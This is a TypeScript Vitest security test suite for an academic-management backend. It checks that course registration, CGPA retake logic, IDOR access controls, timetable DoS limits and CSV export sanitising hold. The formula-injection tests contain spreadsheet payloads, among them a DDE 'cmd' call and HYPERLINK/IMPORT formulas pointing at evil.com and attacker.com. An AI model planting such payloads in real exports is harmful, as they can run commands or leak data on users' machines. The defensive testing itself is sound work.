import { describe, expect, it, vi } from 'vitest';
import { BadRequestException, ConflictException, ForbiddenException } from '@nestjs/common';
import { Prisma } from '@prisma/client';
import { CourseRegistrationService } from '../../course-registration/services/course-registration.service.js';
import { SemesterResultsService } from '../services/semester-results.service.js';
import { TranscriptPdfService } from '../services/transcript-pdf.service.js';
import { FormFillupService } from '../../form-fillup/services/form-fillup.service.js';
import { SubjectCombinationsService } from '../../form-fillup/services/subject-combinations.service.js';
import { AdmitCardService } from '../../form-fillup/services/admit-card.service.js';
import { sanitizeForFormulaInjection } from '../../form-fillup/services/board-export.service.js';
import { TimetableService } from '../../timetable/services/timetable.service.js';
import { TimetableSolverService } from '../../timetable/services/timetable-solver.service.js';
import type { AuthenticatedPrincipal } from '../../../core/tenancy/tenant-context.interface.js';

describe('Phase 3 Adversarial Security & Invariant Suite', () => {
  const tenantA = '11111111-1111-1111-1111-111111111111';

  const studentUserA: AuthenticatedPrincipal = {
    userId: 'usr-student-a',
    tenantId: tenantA,
    role: 'STUDENT',
  };

  const staffUser: AuthenticatedPrincipal = {
    userId: 'usr-staff-1',
    tenantId: tenantA,
    role: 'STAFF',
  };

  // ============================================================================
  // 1. Course Registration: Race Conditions, Capacity & Duplicate Offerings
  // ============================================================================
  describe('1. Course Registration Race Conditions & Capacity Invariants', () => {
    it('blocks submitting duplicate offering IDs in the same request batch', async () => {
      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn({})),
      };
      const mockWindowService = {
        getActiveWindow: vi.fn().mockResolvedValue({
          id: 'win-1',
          startDate: new Date(Date.now() - 10000),
          endDate: new Date(Date.now() + 10000),
          checkDuesCleared: false,
        }),
      };
      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };
      const mockSemesterApi = {
        getCourseOffering: vi.fn(),
      };

      const service = new CourseRegistrationService(
        mockTenantDb as any,
        mockWindowService as any,
        mockSemesterApi as any,
        mockStudentsService as any,
        {} as any,
      );

      await expect(
        service.registerCourses(
          tenantA,
          {
            studentId: 'stu-a',
            termCode: 'SPRING-2026',
            courseOfferingIds: ['offering-1', 'offering-1'], // Duplicate!
            registrationType: 'SELF',
          },
          studentUserA,
        ),
      ).rejects.toThrow(BadRequestException);
    });

    it('blocks registering for two different sections of the same curriculum course in the same term', async () => {
      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn({})),
      };
      const mockWindowService = {
        getActiveWindow: vi.fn().mockResolvedValue({
          id: 'win-1',
          startDate: new Date(Date.now() - 10000),
          endDate: new Date(Date.now() + 10000),
          checkDuesCleared: false,
        }),
      };
      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };
      const mockSemesterApi = {
        getCourseOffering: vi.fn().mockImplementation((_, id) => {
          if (id === 'off-sec-a') {
            return {
              id: 'off-sec-a',
              curriculumCourseId: 'course-cse-111',
              sectionName: 'A',
              status: 'OPEN',
              curriculumCourse: { courseCode: 'CSE-111', creditHours: 3.0 },
            };
          }
          return {
            id: 'off-sec-b',
            curriculumCourseId: 'course-cse-111', // Same curriculum course!
            sectionName: 'B',
            status: 'OPEN',
            curriculumCourse: { courseCode: 'CSE-111', creditHours: 3.0 },
          };
        }),
      };

      const service = new CourseRegistrationService(
        mockTenantDb as any,
        mockWindowService as any,
        mockSemesterApi as any,
        mockStudentsService as any,
        {} as any,
      );

      await expect(
        service.registerCourses(
          tenantA,
          {
            studentId: 'stu-a',
            termCode: 'SPRING-2026',
            courseOfferingIds: ['off-sec-a', 'off-sec-b'],
            registrationType: 'SELF',
          },
          studentUserA,
        ),
      ).rejects.toThrow(/Cannot register for multiple sections of the same course/i);
    });

    it('blocks non-advisor from registering on behalf of students', async () => {
      const mockWindowService = {
        getActiveWindow: vi.fn(),
      };
      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };
      const service = new CourseRegistrationService(
        {} as any,
        mockWindowService as any,
        {} as any,
        mockStudentsService as any,
        {} as any,
      );

      // Student attempting to register on behalf of another student
      await expect(
        service.registerCourses(
          tenantA,
          {
            studentId: 'stu-victim',
            termCode: 'SPRING-2026',
            courseOfferingIds: ['off-1'],
            registrationType: 'ON_BEHALF',
            overrideReason: 'Unauthorized attempt',
          },
          studentUserA,
        ),
      ).rejects.toThrow(ForbiddenException);

      // Staff without Advisor/Admin role
      await expect(
        service.registerCourses(
          tenantA,
          {
            studentId: 'stu-victim',
            termCode: 'SPRING-2026',
            courseOfferingIds: ['off-1'],
            registrationType: 'ON_BEHALF',
            overrideReason: 'Unauthorized staff attempt',
          },
          staffUser,
        ),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  // ============================================================================
  // 2. CGPA & Retake Calculation Invariants & Credit Duplication Protection
  // ============================================================================
  describe('2. CGPA & Retake Calculation Invariants', () => {
    it('retake with HIGHEST_GRADE policy supersedes lower prior grade and does not double-count credits', async () => {
      const mockTx = {
        curriculum: {
          findUnique: vi.fn().mockResolvedValue({
            id: 'curr-1',
            retakePolicy: 'HIGHEST_GRADE',
            courses: [
              {
                id: 'course-cse-101',
                creditHours: 3.0,
                continuousMaxMarks: 40,
                theoryFinalMaxMarks: 60,
                practicalMaxMarks: 0,
                passPercentageContinuous: 40,
                passPercentageTheory: 40,
              },
            ],
          }),
        },
        studentSemesterResult: {
          findUnique: vi.fn().mockResolvedValue(null),
          findMany: vi.fn().mockResolvedValue([]),
          upsert: vi.fn().mockImplementation(({ update, create }: any) => ({
            id: 'res-term-2',
            ...(update || create),
          })),
        },
        studentCourseGrade: {
          // Prior attempt was Grade D (GP 2.00, 3 credits)
          findMany: vi.fn().mockResolvedValue([
            {
              curriculumCourseId: 'course-cse-101',
              creditHours: 3.0,
              gradePoint: 2.0,
              effectiveInCgpa: true,
            },
          ]),
          updateMany: vi.fn().mockResolvedValue({ count: 1 }),
          upsert: vi.fn().mockResolvedValue({}),
        },
      };

      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn(mockTx)),
      };

      const resultsService = new SemesterResultsService(mockTenantDb as any, {} as any);

      // Retake attempt with Grade A+ (100% marks -> GP 4.00)
      const results = await resultsService.computeSemesterResults(tenantA, {
        curriculumId: 'curr-1',
        termCode: 'FALL-2026',
        results: [
          {
            studentId: 'stu-1',
            courseMarks: [
              {
                curriculumCourseId: 'course-cse-101',
                continuousMarks: 40,
                theoryFinalMarks: 60,
              },
            ],
          },
        ],
      });

      const res = results[0]!;
      // CGPA must be exactly 4.00 (not diluted by prior 2.00 or doubled in credit denominator)
      expect(res.cgpa).toBe(4.0);
      // Cumulative credits earned for this 3-credit course must be 3.0, NOT 6.0!
      expect(res.cumulativeCreditsEarned).toBe(3.0);
    });

    it('amendment approval updates letterGrade to match amended gradePoint and recomputes CGPA', async () => {
      const mockTx = {
        semesterResultAmendment: {
          findUnique: vi.fn().mockResolvedValue({
            id: 'amend-1',
            tenantId: tenantA,
            status: 'PENDING',
            requestedById: 'usr-examiner-1',
            courseGradeId: 'grade-1',
            semesterResultId: 'res-1',
            newGradePoint: 4.0,
            semesterResult: { studentId: 'stu-1' },
          }),
          update: vi.fn().mockImplementation(({ data }: any) => ({
            id: 'amend-1',
            status: data.status,
          })),
        },
        studentCourseGrade: {
          update: vi.fn().mockResolvedValue({}),
          findMany: vi.fn().mockResolvedValue([
            { creditHours: 3.0, gradePoint: 4.0, effectiveInCgpa: true },
            { creditHours: 3.0, gradePoint: 3.0, effectiveInCgpa: true },
          ]),
        },
        studentSemesterResult: {
          update: vi.fn().mockImplementation(({ data }: any) => data),
        },
      };

      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn(mockTx)),
      };

      const resultsService = new SemesterResultsService(mockTenantDb as any, {} as any);

      await resultsService.approveResultAmendment(
        tenantA,
        { amendmentId: 'amend-1', action: 'APPROVE' },
        'usr-controller-2', // Distinct approver (two-person rule)
      );

      // Verify course grade update received both gradePoint AND matching letterGrade 'A+'
      expect(mockTx.studentCourseGrade.update).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({
            gradePoint: 4.0,
            letterGrade: 'A+',
          }),
        }),
      );

      // Verify studentSemesterResult was updated with both recomputed SGPA and CGPA
      expect(mockTx.studentSemesterResult.update).toHaveBeenCalledWith(
        expect.objectContaining({
          data: expect.objectContaining({
            sgpa: 3.5, // (4*3 + 3*3)/6 = 21/6 = 3.5
            cgpa: 3.5,
          }),
        }),
      );
    });

    it('rejects self-approval of amendment under two-person integrity rule', async () => {
      const mockTx = {
        semesterResultAmendment: {
          findUnique: vi.fn().mockResolvedValue({
            id: 'amend-1',
            tenantId: tenantA,
            status: 'PENDING',
            requestedById: 'usr-examiner-1',
          }),
        },
      };

      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn(mockTx)),
      };

      const resultsService = new SemesterResultsService(mockTenantDb as any, {} as any);

      await expect(
        resultsService.approveResultAmendment(
          tenantA,
          { amendmentId: 'amend-1', action: 'APPROVE' },
          'usr-examiner-1', // Same user attempting self-approval!
        ),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  // ============================================================================
  // 3. Form Fill-Up & Subject Choices IDOR Defenses
  // ============================================================================
  describe('3. Form Fill-Up IDOR & Data Leakage Protections', () => {
    it('blocks student from submitting subject choices for another student ID', async () => {
      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };

      const service = new SubjectCombinationsService({} as any, mockStudentsService as any);

      await expect(
        service.validateAndSaveStudentChoice(
          tenantA,
          {
            studentId: 'stu-victim-b', // Attacker trying to set choices for victim!
            combinationId: 'comb-1',
            selectedElectiveCodes: ['PHY-101'],
          },
          studentUserA,
        ),
      ).rejects.toThrow(ForbiddenException);
    });

    it('blocks student from probing another students eligibility, attendance, and dues balance', async () => {
      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };

      const service = new FormFillupService(
        {} as any,
        {} as any,
        {} as any,
        mockStudentsService as any,
      );

      await expect(
        service.checkEligibility(
          tenantA,
          'stu-victim-b', // Probing victim's financial dues!
          'window-1',
          studentUserA,
        ),
      ).rejects.toThrow(ForbiddenException);
    });

    it('blocks student from downloading another students admit card PDF', async () => {
      const mockTx = {
        admitCard: {
          findFirst: vi.fn().mockResolvedValue({
            id: 'card-1',
            studentId: 'stu-victim-b',
            formFillup: { window: { examType: 'HSC' } },
          }),
        },
      };

      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn(mockTx)),
      };

      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };

      const service = new AdmitCardService(
        mockTenantDb as any,
        {} as any,
        mockStudentsService as any,
      );

      await expect(service.generateAdmitCardPdf(tenantA, 'card-1', studentUserA)).rejects.toThrow(
        ForbiddenException,
      );
    });

    it('blocks student from downloading another students grade sheet PDF', async () => {
      const mockStudentsService = {
        getStudentByUserId: vi.fn().mockResolvedValue({ id: 'stu-a', userId: studentUserA.userId }),
      };

      const service = new TranscriptPdfService(
        {} as any,
        {} as any,
        {} as any,
        mockStudentsService as any,
      );

      await expect(
        service.generateGradeSheetPdf(tenantA, 'stu-victim-b', 'FALL-2026', studentUserA),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  // ============================================================================
  // 4. Formula Injection & Export Security
  // ============================================================================
  describe('4. Formula Injection Neutralization', () => {
    it('neutralizes all dangerous spreadsheet formula and DDE command prefixes', () => {
      expect(sanitizeForFormulaInjection('=cmd|"/c calc"!A0')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('+SUM(1,2)')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('-HYPERLINK("http://evil.com")')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('@IMPORT("http://attacker.com")')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('\tDANGEROUS_TAB')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('\r\nEVIL_NEWLINE')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('|/C calc!A0')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('   =LEADING_WHITESPACE()')).toMatch(/^'/);
      expect(sanitizeForFormulaInjection('   |DDE_INJECTION')).toMatch(/^'/);
    });

    it('preserves clean academic identifiers and normal strings', () => {
      expect(sanitizeForFormulaInjection('STU-2026-0042')).toBe('STU-2026-0042');
      expect(sanitizeForFormulaInjection('Mathematics I')).toBe('Mathematics I');
      expect(sanitizeForFormulaInjection('100.00')).toBe('100.00');
    });
  });

  // ============================================================================
  // 5. Timetable Solver DoS & Race Condition Defenses
  // ============================================================================
  describe('5. Timetable Solver DoS & Concurrent Conflict Handling', () => {
    it('rejects huge teaching load inputs that exceed max solver units threshold', async () => {
      const solverService = new TimetableSolverService({} as any);

      // Create teaching load requesting 700 units (> MAX_SOLVER_UNITS 600)
      const excessiveLoads = [
        {
          id: 'load-huge',
          sectionId: 'sec-1',
          subjectId: 'sub-1',
          subjectName: 'Big Subject',
          teacherId: 't-1',
          weeklyPeriodsRequired: 700,
          consecutivePeriodsRequired: 1,
          requiresLabRoom: false,
        },
      ];

      await expect(
        solverService.solve(
          ['SUNDAY'],
          [{ id: 'p1', periodNumber: 1, isBreak: false }],
          [{ id: 'r1', name: 'Room 1', code: 'R1', roomType: 'CLASSROOM' }],
          excessiveLoads,
        ),
      ).rejects.toThrow(BadRequestException);
    });

    it('translates database unique constraint collision (P2002) into a 409 ConflictException on slot race', async () => {
      const p2002Error = new Prisma.PrismaClientKnownRequestError(
        'Unique constraint failed on the constraint: uq_timetable_slot_teacher',
        {
          code: 'P2002',
          clientVersion: '5.0.0',
        },
      );

      const mockTx = {
        timetable: {
          findFirst: vi.fn().mockResolvedValue({ id: 'tt-1', status: 'DRAFT' }),
        },
        timetableSlot: {
          findFirst: vi.fn().mockResolvedValue(null), // findFirst passed simultaneously for both racers!
          create: vi.fn().mockRejectedValue(p2002Error), // Database unique constraint caught the race!
        },
        teacherAvailability: {
          findFirst: vi.fn().mockResolvedValue(null),
        },
      };

      const mockTenantDb = {
        run: vi.fn().mockImplementation((_, fn) => fn(mockTx)),
      };

      const timetableService = new TimetableService(mockTenantDb as any, {} as any, {} as any);

      await expect(
        timetableService.addSlot(
          tenantA,
          'tt-1',
          {
            dayOfWeek: 'SUNDAY',
            periodId: 'p-1',
            sectionId: 'sec-1',
            teacherId: 't-1',
            roomId: 'r-1',
            subjectId: 'sub-1',
            subjectName: 'Math',
          },
          staffUser,
        ),
      ).rejects.toThrow(ConflictException);
    });
  });
});
